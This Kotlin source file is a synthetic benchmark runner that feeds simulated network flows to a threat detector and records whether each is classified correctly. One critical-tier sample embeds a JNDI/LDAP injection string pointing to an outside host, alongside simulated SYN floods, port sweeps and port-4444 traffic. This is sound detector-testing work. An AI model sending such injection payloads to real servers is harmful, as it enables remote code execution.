package com.saki.telemetry.engine

import com.saki.telemetry.core.SakCryptoVault
import com.saki.telemetry.data.SimulationRunEntity
import com.saki.telemetry.data.TelemetryRepository
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.withContext
import java.util.UUID
import kotlin.random.Random

/**
 * Pure deterministic 33/33/33/1 synthetic batch benchmark runner executed by
 * [SakBatchSimulationWorker].
 */
class BatchSimulationRunner(
    private val detector: FlowDetector,
    private val orchestrator: CoreKernelOrchestrator,
    private val cryptoVault: SakCryptoVault,
    private val repository: TelemetryRepository
) {
    suspend fun runBatch(
        workload: AuditWorkloadSize,
        onProgress: suspend (AuditProgressState) -> Unit = {}
    ): AuditProgressState = withContext(Dispatchers.Default) {
        val total = workload.count
        val runId = "SIM-${UUID.randomUUID().toString().take(8).uppercase()}"
        val startNs = System.nanoTime()

        // 33% Baseline, 33% Elevated, 33% Critical, 1% Simulated Sensor Input Fault
        val faultTarget = maxOf(1, (total * 0.01f).toInt())
        val baselineTarget = (total * 0.33f).toInt()
        val elevatedTarget = (total * 0.33f).toInt()
        val criticalTarget = total - baselineTarget - elevatedTarget - faultTarget

        onProgress(
            AuditProgressState(
                isRunning = true,
                workStateLabel = "RUNNING",
                selectedWorkload = workload,
                processedCount = 0,
                totalCount = total
            )
        )

        var processed = 0
        var baseCnt = 0
        var basePass = 0
        var elevCnt = 0
        var elevPass = 0
        var critCnt = 0
        var critPass = 0
        var faultCnt = 0
        var faultPass = 0

        val rng = Random(20261107L + total)
        val reportStride = maxOf(25, total / 40)
        val sampleHighlights = mutableListOf<FlowTelemetryPayload>()

        for (index in 0 until total) {
            currentCoroutineContext().ensureActive()

            val bucket = when {
                index < baselineTarget -> 0
                index < baselineTarget + elevatedTarget -> 1
                index < baselineTarget + elevatedTarget + criticalTarget -> 2
                else -> 3
            }

            val payload = buildDeterministicFlow(runId, index, bucket, rng)
            val verdict = detector.evaluateFlowSync(payload)

            when (bucket) {
                0 -> {
                    baseCnt++
                    if (verdict.severityScore < 2.0f && verdict.threatTier == ThreatTier.BASELINE) {
                        basePass++
                    }
                    if (baseCnt == 1) sampleHighlights.add(payload)
                }

                1 -> {
                    elevCnt++
                    if (verdict.severityScore in 5.5f..7.5f && verdict.threatTier == ThreatTier.ELEVATED) {
                        elevPass++
                    }
                    if (elevCnt == 1) sampleHighlights.add(payload)
                }

                2 -> {
                    critCnt++
                    if (verdict.severityScore >= 8.0f && verdict.threatTier == ThreatTier.CRITICAL) {
                        critPass++
                    }
                    if (critCnt == 1) sampleHighlights.add(payload)
                }

                3 -> {
                    faultCnt++
                    if (verdict.sensorFaultDetected && verdict.threatTier == ThreatTier.SENSOR_FAULT) {
                        faultPass++
                    }
                    if (faultCnt == 1) sampleHighlights.add(payload)
                }
            }

            processed++
            if (processed % reportStride == 0 || processed == total) {
                val elapsedMs = maxOf(1L, (System.nanoTime() - startNs) / 1_000_000L)
                val fps = (processed * 1000L) / elapsedMs
                onProgress(
                    AuditProgressState(
                        isRunning = processed < total,
                        workStateLabel = if (processed < total) "RUNNING" else "SUCCEEDED",
                        selectedWorkload = workload,
                        processedCount = processed,
                        totalCount = total,
                        baselineCount = baseCnt,
                        baselinePassed = basePass,
                        elevatedCount = elevCnt,
                        elevatedPassed = elevPass,
                        criticalCount = critCnt,
                        criticalPassed = critPass,
                        faultCount = faultCnt,
                        faultPassed = faultPass,
                        flowsPerSecond = fps,
                        durationMs = elapsedMs,
                        lastCompletedRunId = if (processed == total) runId else null
                    )
                )
            }
        }

        currentCoroutineContext().ensureActive()

        // Route 1 representative highlight from each bucket through the orchestrator + Room
        for (highlight in sampleHighlights) {
            currentCoroutineContext().ensureActive()
            orchestrator.evaluateAndOrchestrate(highlight, persistToVault = true)
        }

        if (faultPass > 0) {
            cryptoVault.rotateKeys(
                reason = "Batch simulation $runId fault-injection assertions verified ($faultPass/$faultTarget)",
                simulatedLockdown = true
            )
        }

        val totalMs = maxOf(1L, (System.nanoTime() - startNs) / 1_000_000L)
        val fps = (total * 1000L) / totalMs
        val allPassed = baseCnt == basePass &&
            elevCnt == elevPass &&
            critCnt == critPass &&
            faultCnt == faultPass

        repository.persistSimulationRun(
            SimulationRunEntity(
                runId = runId,
                totalFlows = total,
                baselineCount = baseCnt,
                baselinePassed = basePass,
                elevatedCount = elevCnt,
                elevatedPassed = elevPass,
                criticalCount = critCnt,
                criticalPassed = critPass,
                faultCount = faultCnt,
                faultPassed = faultPass,
                allAssertionsPassed = allPassed,
                flowsPerSecond = fps,
                durationMs = totalMs,
                completedAtEpochMs = System.currentTimeMillis()
            )
        )

        AuditProgressState(
            isRunning = false,
            workStateLabel = "SUCCEEDED",
            selectedWorkload = workload,
            processedCount = processed,
            totalCount = total,
            baselineCount = baseCnt,
            baselinePassed = basePass,
            elevatedCount = elevCnt,
            elevatedPassed = elevPass,
            criticalCount = critCnt,
            criticalPassed = critPass,
            faultCount = faultCnt,
            faultPassed = faultPass,
            flowsPerSecond = fps,
            durationMs = totalMs,
            lastCompletedRunId = runId
        )
    }

    internal fun buildDeterministicFlow(
        runId: String,
        index: Int,
        bucket: Int,
        rng: Random
    ): FlowTelemetryPayload {
        val srcOctet = 10 + (index % 220)
        val dstOctet = 20 + ((index * 7) % 210)
        return when (bucket) {
            0 -> FlowTelemetryPayload(
                flowId = "$runId-BASE-$index",
                sourceIp = "10.0.4.$srcOctet",
                destinationIp = "10.0.1.$dstOctet",
                destinationPort = if (index % 2 == 0) 443 else 53,
                protocol = if (index % 2 == 0) "TCP" else "UDP",
                payloadBytes = if (index % 2 == 0) {
                    "GET /healthz HTTP/1.1\r\nHost: sim.local\r\n".toByteArray()
                } else {
                    "DNSQUERY sim.local".toByteArray()
                },
                synPacketsPerSec = 3,
                distinctPortsTouched = 1,
                openSockets = 2,
                bytesPerSec = 18_400,
                wifiTofMeters = 4.2f,
                emfSensorReading = 0.38f,
                isSimulated = true
            )

            1 -> when (index % 3) {
                0 -> FlowTelemetryPayload(
                    flowId = "$runId-ELEV-$index",
                    sourceIp = "192.168.44.$srcOctet",
                    destinationIp = "10.0.2.$dstOctet",
                    destinationPort = 8080,
                    protocol = "TCP",
                    payloadBytes = "SYN-SWEEP-SIM-$index".toByteArray(),
                    synPacketsPerSec = 45,
                    distinctPortsTouched = 24,
                    isSimulated = true
                )

                1 -> {
                    val highEntropy = ByteArray(96) { rng.nextInt(33, 126).toByte() }
                    FlowTelemetryPayload(
                        flowId = "$runId-ELEV-$index",
                        sourceIp = "192.168.44.$srcOctet",
                        destinationIp = "1.1.1.1",
                        destinationPort = 53,
                        protocol = "UDP",
                        payloadBytes = highEntropy,
                        synPacketsPerSec = 10,
                        distinctPortsTouched = 1,
                        isSimulated = true
                    )
                }

                else -> FlowTelemetryPayload(
                    flowId = "$runId-ELEV-$index",
                    sourceIp = "192.168.44.$srcOctet",
                    destinationIp = "10.0.9.$dstOctet",
                    destinationPort = 4444,
                    protocol = "TCP",
                    payloadBytes = "RESTRICTED_PORT_SIM_4444".toByteArray(),
                    synPacketsPerSec = 18,
                    distinctPortsTouched = 3,
                    isSimulated = true
                )
            }

            2 -> when (index % 3) {
                0 -> FlowTelemetryPayload(
                    flowId = "$runId-CRIT-$index",
                    sourceIp = "172.16.99.$srcOctet",
                    destinationIp = "10.0.1.$dstOctet",
                    destinationPort = 8443,
                    protocol = "TCP",
                    payloadBytes = "POST /api HTTP/1.1\r\n\r\nrO0ABXNyAC9qYXZh \${jndi:ldap://198.51.100.7/a}".toByteArray(),
                    synPacketsPerSec = 32,
                    isSimulated = true
                )

                1 -> FlowTelemetryPayload(
                    flowId = "$runId-CRIT-$index",
                    sourceIp = "172.16.99.$srcOctet",
                    destinationIp = "10.0.1.$dstOctet",
                    destinationPort = 443,
                    protocol = "TCP",
                    payloadBytes = "SYN_BURST_SIM".toByteArray(),
                    synPacketsPerSec = 1_450,
                    isSimulated = true
                )

                else -> FlowTelemetryPayload(
                    flowId = "$runId-CRIT-$index",
                    sourceIp = "172.16.99.$srcOctet",
                    destinationIp = "10.0.1.$dstOctet",
                    destinationPort = 443,
                    protocol = "TCP",
                    payloadBytes = "WIFI_TOF_SIM_FRAME".toByteArray(),
                    wifiTofMeters = 184.5f,
                    isSimulated = true
                )
            }

            else -> FlowTelemetryPayload(
                flowId = "$runId-FAULT-$index",
                sourceIp = "169.254.0.$srcOctet",
                destinationIp = "127.0.0.1",
                destinationPort = 8081,
                protocol = "TCP",
                payloadBytes = "SIMULATED_SENSOR_FAULT_VECTOR".toByteArray(),
                emfSensorReading = if (index % 2 == 0) Float.NaN else Float.POSITIVE_INFINITY,
                isSimulated = true
            )
        }
    }
}
